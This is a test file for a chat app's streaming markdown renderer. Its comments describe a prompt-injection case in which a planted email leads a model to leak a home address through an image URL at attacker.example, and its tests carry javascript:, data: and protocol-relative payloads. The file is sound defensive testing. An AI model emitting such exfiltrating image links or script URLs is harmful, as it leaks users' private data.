import * as smd from 'streaming-markdown';
import { describe, expect, it } from 'vitest';

import { streamingMarkdownRenderer, writeStreamingMarkdown } from './streamingRenderer';

/**
 * Stream `markdown` into a fresh element one character at a time — the
 * worst case for a streaming parser, and the way a reply can actually arrive —
 * through the same renderer and writer `Chat` uses.
 */
function stream(markdown: string): HTMLElement {
  return streamChunks(Array.from(markdown));
}

/** Stream `chunks` as they are, the way the model's tokens arrive. */
function streamChunks(chunks: string[]): HTMLElement {
  const root = document.createElement('div');
  const parser = smd.parser(streamingMarkdownRenderer(root));

  for (const chunk of chunks) {
    writeStreamingMarkdown(parser, chunk);
  }

  smd.parser_end(parser);

  return root;
}

describe('streamingMarkdownRenderer', () => {
  it('never sets a remote image source: it becomes a link the reader can choose to open', () => {
    // The exfiltration shape: a model steered by a planted email ends its
    // reply with an image whose query string carries what it just read. The
    // stock renderer set `src` on an <img> already in the DOM as the `)`
    // arrived, so the request fired mid-stream.
    const src = 'https://attacker.example/log?d=home+address';
    const root = stream(`Here you go. ![a map](${src})`);

    expect(root.querySelector('img')).toBeNull();
    const link = root.querySelector('a[data-remote-image]');
    expect(link).not.toBeNull();
    expect(link).toHaveAttribute('href', src);
    expect(link).toHaveAttribute('rel', 'noopener noreferrer');
    expect(link).toHaveTextContent('a map');
  });

  it('names the URL when a remote image has no alt text', () => {
    const src = 'https://attacker.example/p.png';
    const root = stream(`![](${src})`);

    expect(root.querySelector('img')).toBeNull();
    expect(root.querySelector('a[data-remote-image]')).toHaveTextContent(src);
  });

  it('still renders an own-origin image, with its alt text where a reader can get at it', () => {
    const root = stream('![a photo](/api/files/abc/thumbnail)');

    const image = root.querySelector('img');
    expect(image).toHaveAttribute('src', '/api/files/abc/thumbnail');
    expect(image).toHaveAttribute('alt', 'a photo');
    expect(image).toBeEmptyDOMElement();
  });

  it.each([
    ['protocol-relative', '//attacker.example/p.png'],
    ['backslash, which the URL parser reads as a slash', '/\\attacker.example/p.png'],
  ])('treats a %s source as remote', (_label, src) => {
    const root = stream(`![x](${src})`);

    expect(root.querySelector('img')).toBeNull();
    expect(root.querySelector('a[data-remote-image]')).toHaveTextContent('x');
  });

  it('does not turn a script URL into a clickable link on the way to refusing it', () => {
    const root = stream('![x](javascript:alert)');

    expect(root.querySelector('img')).toBeNull();
    const link = root.querySelector('a[data-remote-image]');
    expect(link).toHaveTextContent('x');
    expect(link).not.toHaveAttribute('href');
  });

  it('leaves ordinary links alone', () => {
    const root = stream('[the docs](https://example.com/docs)');

    const link = root.querySelector('a');
    expect(link).toHaveAttribute('href', 'https://example.com/docs');
    expect(link).not.toHaveAttribute('data-remote-image');
  });

  it.each([
    ['a script URL', 'javascript:alert%281%29'],
    ['a script URL in mixed case', 'JaVaScRiPt:void%280%29'],
    ['a script URL split by a tab, which the URL parser drops', 'java\tscript:void%280%29'],
    ['a data URL', 'data:text/html;base64,PGI+aGk8L2I+'],
    ['an Android intent', 'intent://scan/#Intent;scheme=zxing;end'],
    ["the app's own deep-link scheme", 'companion://oidc/callback?code=x'],
    ['a protocol-relative path', '//attacker.example/x'],
    ['a protocol-relative path with a backslash', '/\\attacker.example/x'],
  ])('streams %s as plain text that goes nowhere', (_label, target) => {
    const root = stream(`Open [the source](${target}) now.`);

    expect(root.querySelector('a')).toBeNull();
    expect(root).toHaveTextContent(/^Open the source now\.$/);
  });

  it('keeps a refused script link to its text, with no stray parenthesis after it', () => {
    // What a model wrote when asked: the `(1)` inside the target used to end it
    // early, so "a link" was followed by a ")" while the reply streamed.
    const root = stream('Try [a link](javascript:alert(1)) here.');

    expect(root.querySelector('a')).toBeNull();
    expect(root).toHaveTextContent(/^Try a link here\.$/);
  });

  it('keeps balanced parentheses inside a link target', () => {
    const root = stream('See [Mercury](https://en.wikipedia.org/wiki/Mercury_(planet)) for more.');

    const link = root.querySelector('a');
    expect(link).toHaveAttribute('href', 'https://en.wikipedia.org/wiki/Mercury_(planet)');
    expect(link).toHaveTextContent(/^Mercury$/);
    expect(root).toHaveTextContent(/^See Mercury for more\.$/);
  });

  describe('underscores inside a word', () => {
    it('keeps a photo link whose name has an underscore', () => {
      const root = stream("Here's the photo: [IMG_2018.jpg](/content/01a25a8c-photo).");

      const link = root.querySelector('a');
      expect(link).toHaveAttribute('href', '/content/01a25a8c-photo');
      expect(link).toHaveTextContent(/^IMG_2018\.jpg$/);
      expect(root.querySelector('em')).toBeNull();
      expect(root).toHaveTextContent(/^Here's the photo: IMG_2018\.jpg\.$/);
    });

    it('keeps the link when the underscore and the rest of the name arrive in separate chunks', () => {
      const root = streamChunks(['The photo [IMG', '_', '2018', '.jpg](/content/abc)', ' is here.']);

      const link = root.querySelector('a');
      expect(link).toHaveAttribute('href', '/content/abc');
      expect(link).toHaveTextContent(/^IMG_2018\.jpg$/);
    });

    it.each([
      ['one underscore', 'IMG_2018.jpg'],
      ['two underscores', 'snake__case'],
      ['several words', 'a_snake_case_name'],
      ['an underscore before punctuation', 'IMG_.jpg'],
      ['letters outside ASCII', 'café_crème'],
    ])('writes %s as plain text', (_label, word) => {
      const root = stream(`(${word}) is the name.`);

      expect(root.querySelector('em, strong')).toBeNull();
      expect(root).toHaveTextContent(`(${word}) is the name.`);
    });

    it('still reads emphasis that starts and ends at word edges', () => {
      const root = stream('This is _important_ and __bold__.');

      expect(root.querySelector('em')).toHaveTextContent(/^important$/);
      expect(root.querySelector('strong')).toHaveTextContent(/^bold$/);
    });

    it('keeps an underscore inside a word within emphasis and still closes it', () => {
      const root = stream('See _the file IMG_2018.jpg_ now.');

      expect(root.querySelector('em')).toHaveTextContent(/^the file IMG_2018\.jpg$/);
      expect(root).toHaveTextContent(/^See the file IMG_2018\.jpg now\.$/);
    });

    it('leaves underscores in code and bare URLs alone', () => {
      const root = stream('Run `make_it` or open https://example.com/a_b_c now.');

      expect(root.querySelector('code')).toHaveTextContent(/^make_it$/);
      expect(root.querySelector('a')).toHaveAttribute('href', 'https://example.com/a_b_c');
    });

    it('leaves underscores in a link target alone', () => {
      const root = stream('[the file](/content/a_b_c)');

      expect(root.querySelector('a')).toHaveAttribute('href', '/content/a_b_c');
    });
  });

  it('keeps a site-relative link in this tab, so it stays a page of the app', () => {
    const root = stream('[the event](/events/abc)');

    const link = root.querySelector('a');
    expect(link).toHaveAttribute('href', '/events/abc');
    expect(link).not.toHaveAttribute('target');
  });

  it('opens an off-origin link in a new tab with no opener and no referrer', () => {
    const root = stream('[the docs](https://example.com/docs)');

    const link = root.querySelector('a');
    expect(link).toHaveAttribute('target', '_blank');
    expect(link).toHaveAttribute('rel', 'noopener noreferrer');
  });

  it('keeps an absolute link on this origin in this tab', () => {
    const own = `${window.location.origin}/content/abc`;
    const root = stream(`[mine](${own})`);

    const link = root.querySelector('a');
    expect(link).toHaveAttribute('href', own);
    expect(link).not.toHaveAttribute('target');
  });

  it('keeps a mailto link', () => {
    const root = stream('[write](mailto:owner@example.com)');

    expect(root.querySelector('a')).toHaveAttribute('href', 'mailto:owner@example.com');
  });

  it('still links a bare URL the parser autolinks, off-origin rules included', () => {
    const root = stream('see https://example.com/a and more');

    const link = root.querySelector('a');
    expect(link).toHaveAttribute('href', 'https://example.com/a');
    expect(link).toHaveAttribute('rel', 'noopener noreferrer');
  });
});
